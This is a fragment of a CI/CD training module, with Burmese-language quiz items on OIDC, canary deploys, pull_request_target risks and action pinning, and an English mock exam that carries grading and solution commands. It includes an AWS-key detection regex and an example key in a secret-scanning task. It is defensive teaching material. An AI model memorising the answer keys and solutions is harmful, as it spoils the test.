      type: "mcq",
      conceptIds: ["ch11.basics"],
      sectionRef: "CI.3",
      promptMy: "GitHub Actions မှ AWS သို့ deploy လုပ်ရာတွင် long-lived static `AWS_ACCESS_KEY_ID` များ မသိမ်းဘဲ အလုံခြုံဆုံး authenticate လုပ်နည်းမှာ အဘယ်နည်း။",
      options: [
        "OIDC Federation (id-token: write) ဖြင့် AWS STS မှ short-lived temporary credentials ရယူခြင်း",
        "AWS keys များကို Dockerfile ထဲ ENV ဖြင့် ထည့်ထားခြင်း",
        "Root account password ကို GitHub Secrets ထဲ သိမ်းခြင်း",
        "Public S3 bucket ထဲ keys တင်ထားခြင်း"
      ],
      answer: "OIDC Federation (id-token: write) ဖြင့် AWS STS မှ short-lived temporary credentials ရယူခြင်း",
      explainMy: "OIDC သည် static secrets လုံးဝမလိုဘဲ job တစ်ခုချင်းစီအတွက် သက်တမ်းတို STS token ကိုသာ ထုတ်ပေးသည်။",
      distractorWhyMy: {
        "AWS keys များကို Dockerfile ထဲ ENV ဖြင့် ထည့်ထားခြင်း": "Image layers ထဲ credentials leak ဖြစ်သွားမည်။",
        "Root account password ကို GitHub Secrets ထဲ သိမ်းခြင်း": "Root account ကို automation တွင် ဘယ်တော့မှ မသုံးရ။",
        "Public S3 bucket ထဲ keys တင်ထားခြင်း": "ချက်ချင်း account hijack ခံရမည်။"
      },
      difficulty: "core",
    },
    {
      id: "QCI.3",
      type: "mcq",
      conceptIds: ["ch11.basics"],
      sectionRef: "CI.4",
      promptMy: "Production traffic 5% ကိုသာ version အသစ်သို့ အရင်လွှဲပြီး error rate နှင့် latency စောင့်ကြည့်ကာ အဆင်ပြေမှ 100% တိုးသွားသော deployment strategy မှာ အဘယ်နည်း။",
      options: [
        "Canary Deployment",
        "Recreate (Downtime) Deployment",
        "Manual FTP Upload",
        "Single-Stage Build"
      ],
      answer: "Canary Deployment",
      explainMy: "Canary release သည် blast radius ကို 5% အထိ လျှော့ချပေးပြီး metrics ကောင်းမှ progressive rollout လုပ်သည်။",
      distractorWhyMy: {
        "Recreate (Downtime) Deployment": "Old version အားလုံးပိတ်ပြီးမှ new version ဖွင့်၍ downtime ဖြစ်သည်။",
        "Manual FTP Upload": "Unautomated, error-prone deploy နည်းဟောင်းဖြစ်သည်။",
        "Single-Stage Build": "Container build technique ဖြစ်ပြီး deployment strategy မဟုတ်ပါ။"
      },
      difficulty: "core",
    },
    {
      id: "QCI.4",
      type: "spot-the-bug",
      conceptIds: ["ch11.basics"],
      sectionRef: "CI.6",
      promptMy: "Public repository ၏ workflow တစ်ခုတွင် `on: pull_request_target` ဖြင့် `actions/checkout` ကို `ref: ${{ github.event.pull_request.head.sha }}` ဟု ချိန်၍ `npm test` run ထားသည်။ ၎င်းသည် အဘယ်ကြောင့် critical security vulnerability ဖြစ်သနည်း။",
      options: [
        "pull_request_target သည် repo secrets နှင့် write token ပါရှိနေသဖြင့် fork attacker က PR ထဲ malicious test script ထည့်၍ secrets ခိုးယူနိုင်သည်",
        "npm test သည် Linux runner ပေါ်တွင် မ run နိုင်သောကြောင့်",
        "YAML syntax error ဖြစ်သောကြောင့်",
        "GitHub Actions cache မအလုပ်လုပ်တော့သောကြောင့်"
      ],
      answer: "pull_request_target သည် repo secrets နှင့် write token ပါရှိနေသဖြင့် fork attacker က PR ထဲ malicious test script ထည့်၍ secrets ခိုးယူနိုင်သည်",
      explainMy: "Untrusted fork code ကို run ရန် secrets မပါသော `on: pull_request` (read-only token) ကိုသာ အမြဲသုံးရမည်။",
      distractorWhyMy: {
        "npm test သည် Linux runner ပေါ်တွင် မ run နိုင်သောကြောင့်": "Runner capability ပြဿနာမဟုတ်ဘဲ privilege escalation / secret exfiltration bug ဖြစ်သည်။",
        "YAML syntax error ဖြစ်သောကြောင့်": "Valid YAML ဖြစ်သော်လည်း အလွန်အန္တရာယ်များသော security flaw ဖြစ်သည်။",
        "GitHub Actions cache မအလုပ်လုပ်တော့သောကြောင့်": "Cache နှင့် မဆိုင်ပါ။"
      },
      difficulty: "core",
    },
    {
      id: "QCI.5",
      type: "mcq",
      conceptIds: ["ch11.basics"],
      sectionRef: "CI.6",
      promptMy: "Third-party GitHub Action တစ်ခုကို supply-chain tag-hijacking attack မှ ကာကွယ်ရန် အလုံခြုံဆုံး pin လုပ်နည်းမှာ အဘယ်နည်း။",
      options: [
        "uses: org/action@<full-40-char-commit-sha> (immutable commit SHA ဖြင့် pin လုပ်ခြင်း)",
        "uses: org/action@main",
        "uses: org/action@v1 (mutable major tag)",
        "uses: org/action@latest"
      ],
      answer: "uses: org/action@<full-40-char-commit-sha> (immutable commit SHA ဖြင့် pin လုပ်ခြင်း)",
      explainMy: "Git tags (`@v1`) နှင့် branches (`@main`) များကို maintainer account compromised ဖြစ်လျှင် force-push ပြောင်းနိုင်သော်လည်း 40-char Git commit SHA သည် immutable ဖြစ်သည်။",
      distractorWhyMy: {
        "uses: org/action@main": "Branch tip သည် အချိန်မရွေး ပြောင်းနိုင်၍ အန္တရာယ်အများဆုံးဖြစ်သည်။",
        "uses: org/action@v1 (mutable major tag)": "Tag hijacking (e.g. tj-actions incident) တွင် mutable tags များကို attacker က ပြန်ရွှေ့ခဲ့သည်။",
        "uses: org/action@latest": "Unpinned mutable reference ဖြစ်သည်။"
      },
      difficulty: "core",
    },
  ],
  mockExam: {
    id: "exam-cicd-1",
    code: "CICD-01",
    title: "CI/CD Mock Exam — Workflow Hardening, OIDC, Quality Gates & Rollback Logic",
    durationMinutes: 60,
    passPercent: 70,
    targetDistro: "Rocky Linux 9/10 (YAML / Shell / CI Gates)",
    overviewEn:
      "Blind performance-based CI/CD Engineering exam. Remediate a vulnerable GitHub Actions workflow, configure OIDC least-privilege permissions and job dependencies, build a secret-scanning quality gate, and implement an automated canary rollback check.",
    tasks: [
      {
        id: "EC-T1",
        title: "Harden GitHub Actions Workflow (Least Privilege + OIDC + No Injection)",
        points: 35,
        domain: "Workflow Security (CI.2 / CI.3)",
        risk: "modifies-files",
        ticketPromptEn:
          "Fix /var/tmp/ci_exam_1/deploy.yml so that: (1) top-level permissions set `contents: read`, (2) job 'deploy' depends on `needs: [test]` and grants `id-token: write`, and (3) PR title is passed via `env:` instead of inline `${{ github.event.pull_request.title }}` inside `run:`.",
        requirementsEn: [
          "Top-level `contents: read`",
          "deploy job has `needs: [test]` and `id-token: write`",
          "Zero inline `${{ github.event.pull_request.title }}` on any `run:` line",
        ],
        setupCmd:
          "rm -rf /var/tmp/ci_exam_1 && mkdir -p /var/tmp/ci_exam_1 && cat <<'EOF' > /var/tmp/ci_exam_1/deploy.yml\nname: Deploy\non: [pull_request]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"${{ github.event.pull_request.title }}\"\n  deploy:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo deploying\nEOF",
        gradeCmd:
          "F=/var/tmp/ci_exam_1/deploy.yml; grep -q 'contents: read' \"$F\" && grep -q 'id-token: write' \"$F\" && grep -q 'needs: \\[test\\]' \"$F\" && ! grep -q 'run:.*github\\.event\\.' \"$F\" && echo 'PASS: EC-T1 (35/35)' || echo 'FAIL: EC-T1'",
        solutionCmd:
          "cat <<'EOF' > /var/tmp/ci_exam_1/deploy.yml\nname: Deploy\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          PR_TITLE: ${{ github.event.pull_request.title }}\n        run: printf '%s\\n' \"$PR_TITLE\"\n  deploy:\n    needs: [test]\n    permissions:\n      contents: read\n      id-token: write\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo deploying\nEOF",
        cleanCmd: "rm -rf /var/tmp/ci_exam_1",
      },
      {
        id: "EC-T2",
        title: "Implement Automated Secret-Leak CI Gate Script",
        points: 30,
        domain: "CI Security Gates (CI.1 / CI.3)",
        risk: "modifies-files",
        ticketPromptEn:
          "Create an executable script /var/tmp/ci_exam_2/scan.sh that scans a target file passed as \"$1\" for AWS access keys matching `AKIA[0-9A-Z]{16}`. It must exit 1 if found and exit 0 if clean.",
        requirementsEn: [
          "/var/tmp/ci_exam_2/scan.sh is executable",
          "Exits 1 on /var/tmp/ci_exam_2/leaked.txt and exits 0 on /var/tmp/ci_exam_2/clean.txt",
        ],
        setupCmd:
          "rm -rf /var/tmp/ci_exam_2 && mkdir -p /var/tmp/ci_exam_2 && echo 'KEY=AKIAIOSFODNN7EXAMPLE' > /var/tmp/ci_exam_2/leaked.txt && echo 'KEY=safe_placeholder' > /var/tmp/ci_exam_2/clean.txt",
        gradeCmd:
          "S=/var/tmp/ci_exam_2/scan.sh; [ -x \"$S\" ] && ! \"$S\" /var/tmp/ci_exam_2/leaked.txt >/dev/null 2>&1 && \"$S\" /var/tmp/ci_exam_2/clean.txt >/dev/null 2>&1 && echo 'PASS: EC-T2 (30/30)' || echo 'FAIL: EC-T2'",
        solutionCmd:
          "cat <<'EOF' > /var/tmp/ci_exam_2/scan.sh\n#!/bin/sh\nif grep -qE 'AKIA[0-9A-Z]{16}' \"$1\"; then\n  echo 'SECRET_LEAK_DETECTED' >&2\n  exit 1\nfi\nexit 0\nEOF\nchmod +x /var/tmp/ci_exam_2/scan.sh",
        cleanCmd: "rm -rf /var/tmp/ci_exam_2",
      },
      {
        id: "EC-T3",
        title: "Build Automated Canary Metric Decision Gate",
        points: 35,
        domain: "Progressive Delivery (CI.4)",
        risk: "modifies-files",
        ticketPromptEn:
          "Create an executable script /var/tmp/ci_exam_3/canary_gate.sh that accepts an integer 5xx error count as \"$1\". If \"$1\" is greater than 2, print 'ROLLBACK' and exit 1; otherwise print 'PROMOTE' and exit 0.",
        requirementsEn: [
          "canary_gate.sh 0 -> prints 'PROMOTE' and exits 0",
          "canary_gate.sh 5 -> prints 'ROLLBACK' and exits 1",
        ],
        setupCmd: "rm -rf /var/tmp/ci_exam_3 && mkdir -p /var/tmp/ci_exam_3",
        gradeCmd:
          "S=/var/tmp/ci_exam_3/canary_gate.sh; [ -x \"$S\" ] && [ \"$(\"$S\" 0)\" = 'PROMOTE' ] && [ \"$(\"$S\" 5 || true)\" = 'ROLLBACK' ] && ! \"$S\" 5 >/dev/null 2>&1 && echo 'PASS: EC-T3 (35/35)' || echo 'FAIL: EC-T3'",
        solutionCmd:
          "cat <<'EOF' > /var/tmp/ci_exam_3/canary_gate.sh\n#!/bin/sh\nif [ \"$1\" -gt 2 ]; then\n  echo 'ROLLBACK'\n  exit 1\nfi\necho 'PROMOTE'\nexit 0\nEOF\nchmod +x /var/tmp/ci_exam_3/canary_gate.sh",
        cleanCmd: "rm -rf /var/tmp/ci_exam_3",
      },
    ],
  },
};
